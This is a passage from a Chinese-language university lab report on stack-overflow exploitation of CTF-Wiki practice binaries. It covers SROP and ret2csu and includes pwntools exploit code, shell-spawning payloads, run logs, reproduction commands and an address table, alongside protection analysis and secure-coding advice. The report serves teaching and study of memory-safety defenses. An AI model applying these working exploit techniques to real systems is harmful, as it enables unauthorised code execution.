f2.rax = constants.SYS_execve
f2.rdi = stack + 0x200
f2.rsi = 0
f2.rdx = 0
f2.rsp = stack
f2.rip = 0x4000be

payload2 = p64(0x4000b0) + b"C" * 8 + bytes(f2)
payload2 = payload2.ljust(0x200, b"\x00") + b"/bin/sh\x00"
p.send(payload2)
```

这里必须把字符串放在 `0x200`，而不是 `0x120`：

- `SigreturnFrame` 长度是 `0x130`；
- 从 `stack+0x10` 开始放 frame，结束于 `stack+0x140`；
- 如果把 `/bin/sh` 放在 `stack+0x120`，它会覆盖 frame 的尾部，导致 sigreturn 恢复到错误的 `rip/rsp`。

随后再发送 15 字节触发第二次 sigreturn：

```python
p.send(p64(0x4000be) + b"\x00" * 7)
```

内核恢复：

```text
rax = 59       -> execve
rdi = stack+0x200 -> "/bin/sh"
rsi = 0
rdx = 0
rip = 0x4000be -> syscall; ret
```

执行 `execve("/bin/sh", NULL, NULL)`，当前进程被 `/bin/sh` 替换，得到 shell。

### 5.6 完整 exploit 与运行结果

核心代码（完整文件为 `src/solution/exp_srop.py`）：

```python
START = 0x4000B0
SYSCALL_RET = 0x4000BE
STRING_OFF = 0x200

def frame_read(dst):
    f = SigreturnFrame()
    f.rax = constants.SYS_read
    f.rdi = 0
    f.rsi = dst
    f.rdx = 0x400
    f.rsp = dst
    f.rip = SYSCALL_RET
    return bytes(f)

def frame_execve(path_addr):
    f = SigreturnFrame()
    f.rax = constants.SYS_execve
    f.rdi = path_addr
    f.rsi = 0
    f.rdx = 0
    f.rsp = path_addr - STRING_OFF
    f.rip = SYSCALL_RET
    return bytes(f)
```

原生 x86_64 Linux（glibc 2.35）实测：

```text
[*] stack leak = 0x7ffe87320733
[*] payload1 = 0x140 字节（start + 8 填充 + frame）
[*] 第一次 sigreturn -> read(0, stack, 0x400)
[*] 第二次 sigreturn -> execve("/bin/sh", 0, 0)
PWNED
uid=1234(user) gid=1234(user) groups=1234(user)
x86_64
[+] 验证标记 PWNED 已出现，exploit 成功
```

### 5.7 为什么这道题算“高级”

与 ret2csu 相比，SROP 的难点不在“拼 gadget”，而在“理解内核恢复上下文的数据结构”：

| 维度 | ret2csu（中级） | SROP（高级） |
|---|---|---|
| 控制对象 | 利用现成 `pop`/`call` gadget 设置 3 个参数 | 伪造整个 `sigcontext`，一次恢复全部寄存器 |
| 前置条件 | 程序中有 `__libc_csu_init` | 程序中有 `syscall; ret`，能把 `rax` 设为 15 |
| 关键难点 | `r12+rbx*8` 的间接调用、`0x38` 收尾填充 | signal frame 布局、栈迁移、15 字节触发 |
| 栈的要求 | 当前栈可写、可放下 ROP 链 | 必须知道一个可写地址，且 frame 不能被字符串覆盖 |
| 防御对抗 | Full RELRO、CET、seccomp | seccomp 过滤 `rt_sigreturn`、CET/Shadow Stack、内核校验 |

本题还展示了一个重要的工程细节：**read 的返回字节数就是 rax 的值**。SROP 需要 `rax=15`，所以不能简单发送 15 字节以上的 frame；必须先放 frame，再单独发送恰好 15 字节的“返回地址 + 7 字节填充”，让 `read` 的返回值精确等于 15。这个“用 I/O 返回值设置寄存器”的技巧，是 SROP 区别于普通 ROP 的核心。

### 5.8 环境差异与可复现性

SROP 在 **原生 x86_64 Linux** 上验证通过。Docker Desktop（Apple Silicon）的 `linux/amd64` 容器通过 Rosetta 运行 x86_64 二进制，初始栈可能落在 `0x7fffffffff43` 这类靠近 1GB 匿名映射末尾的位置；第一次写入 0x130 字节的 frame 会跨出映射，导致 `SIGSEGV`。这不是 exploit 逻辑错误，而是 Rosetta 用户态地址布局与原生 Linux 的差异。因此：

- ret2csu 与 6 个 32 位基础案例在 `sss-lab2a` 容器中复现；
- SROP 在原生 x86_64 Linux 上复现，日志保存为 `evidence/ret2srop_native.log`；
- 报告和脚本都明确记录这一环境边界，不把原生结果伪装成容器结果。

---

## 6 防护机制对照与绕过分析

| 案例 | NX | ASLR | PIE | Canary | RELRO | 绕过关键 |
|---|---|---|---|---|---|---|
| ret2text | 开 | 开 | 关 | 无 | Partial | 复用 `.text` 中现成的 `system("/bin/sh")` 序列 |
| ret2shellcode | 关* | 开 | 关 | 无 | Partial | `.bss` 可执行（旧内核语义） |
| ret2syscall | 开 | 开 | 关 | 无 | Partial | 静态二进制中的 `pop/int 0x80` gadget |
| ret2libc1 | 开 | 开 | 关 | 无 | Partial | 固定 `system@plt` + 固定 `/bin/sh` |
| ret2libc2 | 开 | 开 | 关 | 无 | Partial | `gets` 写 `buf2`，再 `system(buf2)` |
| ret2libc3 | 开 | 开 | 关 | 无 | Partial | `puts@got` 泄漏 libc 基址 |
| ret2csu | 开 | 开 | 关 | 无 | Partial | `write@got` 泄漏 + csu 通用 gadget |
| SROP | 开 | 开 | 关 | 无 | No RELRO | `sigreturn` 恢复全部寄存器 + 栈迁移 |

\* ret2shellcode 的 NX 状态取决于内核是否实现 `READ_IMPLIES_EXEC`；二进制本身请求了可执行栈，`.bss` 并不是天然的 RWX 段。

从防御角度看，这些案例分别被以下机制阻断：

- **Canary**：所有 `gets`/`read` 溢出在覆盖返回地址前都会破坏金丝雀，`__stack_chk_fail` 直接终止；本题全部未开启。
- **PIE**：ret2text 的 `0x0804863a`、ret2libc1 的 `system@plt` 都会随机化；需要先泄漏代码基址。
- **Full RELRO**：GOT 只读，ret2libc3/ret2csu 的“读 GOT 泄漏”仍然可行（读不受影响），但“写 GOT 劫持”会被阻断。
- **NX**：ret2shellcode 失效；需要 ROP、`mprotect` 或 JIT 喷射。
- **CET / Shadow Stack**：`ret` 的目标必须与 `call` 压入的返回地址匹配，传统 ROP 链会失败；需要转向 JOP/COP 或数据导向攻击。
- **seccomp**：即使拿到 `execve`，也可能被过滤；需要 `open/read/write` 的 ORW 链。

安全编码建议：禁用 `gets`，使用 `fgets`/`read` 并检查长度；编译时开启 `-fstack-protector-strong`、`-fPIE -pie`、`-Wl,-z,relro,-z,now`、`-z noexecstack`；对输入长度做严格校验。

---

## 7 问题排查与工程细节

### 7.1 ret2syscall 二进制不完整

仓库中最初的 `binaries/ret2syscall` 只有 272192 字节，`readelf` 报 “missing section headers”，`ROPgadget` 无法正常枚举 gadget。对照 CTF-Wiki 官方 `rop` 二进制（735740 字节）后确认是下载不完整。处理方式：

1. 保留原文件到 `binaries/legacy/ret2syscall.broken`；
2. 从 CTF-Wiki `ctf-challenges` 仓库重新获取官方 `rop`，命名为 `ret2syscall`；
3. 用 `elf.read()` 校验 `pop eax; ret`、`pop edx; pop ecx; pop ebx; ret`、`int 0x80` 与 `/bin/sh` 的字节，再运行 exploit。

### 7.2 Apple Silicon 下 gdb 无法读取 32 位寄存器

在 Docker（`linux/amd64`，Apple Silicon）中执行 gdb，任意 `info registers` 都返回：

```text
Couldn't get registers: Input/output error.
```

原因是 32 位程序由 qemu 用户态模拟执行，qemu 对 `ptrace` 的寄存器读写支持不完整，不是权限或 gdb 安装问题。解决方式：把 gdb 调试放到原生 x86_64 Linux（云主机）上完成；偏移测量结果与容器内 exploit 的实际偏移一致（112/104），说明结论可信。

### 7.3 ret2shellcode 在容器内失败

容器内直接运行 ret2shellcode 会在 `ret` 到 `buf2` 后立即 SIGSEGV；`/proc/self/maps` 显示 `buf2` 所在段为 `rw-p`。在原生 Linux 上用 `setarch -X` 打开 `READ_IMPLIES_EXEC` 后成功。结论：这是 qemu 用户态与内核 personality 的差异，不是 payload 错误。脚本保留 `--compat` 开关，并在报告中明确标注运行环境。

### 7.4 ret2libc3 第二阶段偏移

最初按 112 构造第二阶段，程序在 `system` 前崩溃；gdb 连续两次命中断点后看到 `1st offset=112`、`2nd offset=104`。原因在 3.6.3 已述：`and esp, -16` 使第二次进入 `main` 时 `buf` 与 `ebp` 的距离缩短 8 字节。改用 104 后成功。

### 7.5 ret2libc2 方案 A 的栈布局

最初只写了 `[gets][system][buf2]`，少了 system 的参数槽，导致 `system` 读取到错误指针。补成 `[gets][system][buf2][buf2]` 后成功；这也说明“用 ret 进入函数”与“用 call 进入函数”的栈布局差异必须显式建模。

### 7.6 libc 版本匹配

ret2libc3 与 ret2csu 都必须使用**运行时实际加载的 libc** 的偏移。脚本通过 `ELF("/lib32/libc.so.6")` 与 `ELF("/lib/x86_64-linux-gnu/libc.so.6")` 动态读取，而不是硬编码博客中的旧版本偏移。容器（2.31）与云主机（2.35）的日志数值不同，但方法一致。

---

## 8 总结

本实验从最简单的“覆盖返回地址跳到后门”开始，逐步过渡到“复用 PLT”“构造系统调用”“泄漏 libc 基址”，最后在 64 位下用 `__libc_csu_init` 解决“缺少 `pop rdx`”的问题。核心收获可以归纳为三点：

1. **ROP 的本质是控制流与数据流的组合**：返回地址决定“下一步执行哪里”，栈上的布局决定“函数看到什么参数”。32 位靠栈，64 位靠寄存器，但建模方法相同。
2. **偏移和地址必须动态验证**：源码里的 `char buf[100]` 不等于偏移 100；编译器填充、`and esp, -16`、二次进入函数都会改变布局。gdb 断点 + 字节校验是最可靠的手段。
3. **保护机制决定利用路径**：NX 把“写代码”变成“拼 gadget”，ASLR 把“固定地址”变成“先泄漏”，PIE 把“代码地址”也随机化，Canary 则直接切断“覆盖返回地址”这条路。理解每一层保护，才能解释 payload 为什么长这样。

附加题一的 ret2csu 让我第一次完整地把“通用 gadget + 三阶段内存布局 + libc 泄漏”串起来；相比直接背 payload，更重要的是理解 `rbx/rbp` 的循环约束、`0x38` 填充的来源，以及为什么 `execve` 比 `system` 更稳。

附加题二的 SROP 则把视角从“拼 gadget”推到“伪造内核恢复上下文”：在没有 `pop`、没有 `system`、没有 `/bin/sh` 的 408 字节程序里，只靠 `read`、`write`、`rt_sigreturn` 三个系统调用就拿到 shell。实现过程中最大的坑不是 payload 长度，而是 `SigreturnFrame` 的实际大小（0x130）与字符串偏移（必须放到 0x200）；另一个坑是 Apple Silicon 的 Rosetta 栈布局会让第一次 frame 写入越过映射边界，因此 SROP 必须放到原生 x86_64 上验证。把“环境差异”写进报告，而不是把失败藏起来，也是实验可信度的一部分。

---

## 9 参考文献

1. CTF-Wiki. *ret2text / ret2shellcode / ret2syscall / ret2libc*. <https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/>
2. CTF-Wiki. *中级 ROP（ret2csu）*. <https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/>
3. CTF-Wiki. *ctf-challenges 题目仓库*. <https://github.com/ctf-wiki/ctf-challenges>
4. HITCON Training. *level5 / ret2csu*. <https://github.com/scwuaptx/HITCON-Training>
5. pwntools Documentation. <https://docs.pwntools.com/>
6. System V Application Binary Interface, AMD64 Architecture Processor Supplement.
7. Linux `elf_read_implies_exec` / `READ_IMPLIES_EXEC` 相关内核实现（`arch/x86/include/asm/elf.h`）。
8. CTF-Wiki. *SROP（Sigreturn-Oriented Programming）*. <https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/srop/>
9. Bosman E., Bos H. *Framing Signals—A Return to Portable Shellcode*. IEEE S&P 2014.（SROP 原始论文）
10. Linux man-pages. *signal(7)*、*sigreturn(2)*、*rt_sigreturn(2)*. <https://man7.org/linux/man-pages/>

---

## 附录 A　目录结构

```text
.                                # 仓库根目录 = Lab 2A 项目
├── Dockerfile                   # Ubuntu 20.04 + gcc-multilib + pwntools
├── README.md                    # 项目说明与复现入口
├── binaries/                    # 8 个题目二进制
│   ├── ret2text  ret2shellcode  ret2syscall
│   ├── ret2libc1 ret2libc2 ret2libc3
│   ├── level5
│   ├── smallest                 # SROP 高级附加题（408 字节）
│   └── legacy/                  # 修复前的损坏文件（留档）
├── src/solution/
│   ├── common.py                # 公共参数与 shell 验证
│   ├── exp_ret2text.py
│   ├── exp_ret2shellcode.py
│   ├── exp_ret2syscall.py
│   ├── exp_ret2libc1.py
│   ├── exp_ret2libc2.py         # --scheme a|b
│   ├── exp_ret2libc3.py         # --off2 104
│   ├── exp_ret2csu.py           # 附加题一
│   ├── exp_srop.py              # 附加题二（SROP）
│   ├── static_report.py         # checksec/符号/gadget/libc 证据
│   ├── gdb_offsets.sh           # gdb 动态偏移测量
│   ├── collect_evidence.sh      # 一键复现
│   └── source/                  # 官方 C 源码 + smallest 还原汇编
├── evidence/                    # 真实运行日志与静态分析输出
├── docs/
│   ├── experiment2A.md          # 实验要求整理
│   ├── report.md                # 本报告
│   ├── report.pdf               # 打印版
│   └── demo.mp4                 # 演示视频（8 个案例，含两个附加题）
├── tools/                       # 报告与视频生成脚本
└── submission/                  # 按课程命名规则打包的提交文件
```

## 附录 B　复现方法

```bash
# 构建镜像（在仓库根目录）
docker build --platform linux/amd64 -t sss-lab2a .

# 进入容器
docker run --rm -it --platform linux/amd64 \
  -v "$PWD":/pwn -w /pwn sss-lab2a

# 单个案例
cd src/solution
python3 exp_ret2text.py --cmd 'echo PWNED; id'

# 全部案例（ret2shellcode 需 --compat 与原生内核语义）
bash collect_evidence.sh
```

在原生 x86_64 Linux 上，ret2shellcode 使用：

```bash
python3 exp_ret2shellcode.py --compat --cmd 'echo PWNED; id'
```

SROP 也建议在原生 x86_64 Linux 上运行：

```bash
python3 exp_srop.py --cmd 'echo PWNED; id'
```

## 附录 C　地址与偏移速查表

| 项目 | 地址 / 偏移 |
|---|---|
| 基础题返回地址偏移 | `112`（`0x70`） |
| ret2text 目标 | `0x0804863a` |
| ret2shellcode `buf2` | `0x0804a080` |
| ret2syscall `pop eax; ret` | `0x080bb196` |
| ret2syscall `pop edx; pop ecx; pop ebx; ret` | `0x0806eb90` |
| ret2syscall `int 0x80` | `0x08049421` |
| ret2syscall `/bin/sh` | `0x080be408` |
| ret2libc1 `system@plt` | `0x08048460` |
| ret2libc1 `/bin/sh` | `0x08048720` |
| ret2libc2 `gets@plt` / `system@plt` / `buf2` | `0x08048460` / `0x08048490` / `0x0804a080` |
| ret2libc2 `pop ebx; ret` | `0x0804843d` |
| ret2libc3 `puts@plt` / `puts@got` / `main` | `0x08048460` / `0x0804a018` / `0x08048618` |
| ret2libc3 第二阶段偏移 | `104`（`0x68`） |
| level5 溢出偏移 | `136`（`0x88`） |
| level5 `csu_end` / `csu_front` | `0x40061a` / `0x400600` |
| level5 `write@got` / `read@got` / `bss` | `0x601018` / `0x601020` / `0x601040` |
| smallest `_start` / `syscall; ret` | `0x4000b0` / `0x4000be` |
| SROP `SigreturnFrame` 长度 / 字符串偏移 | `0x130` / `0x200` |
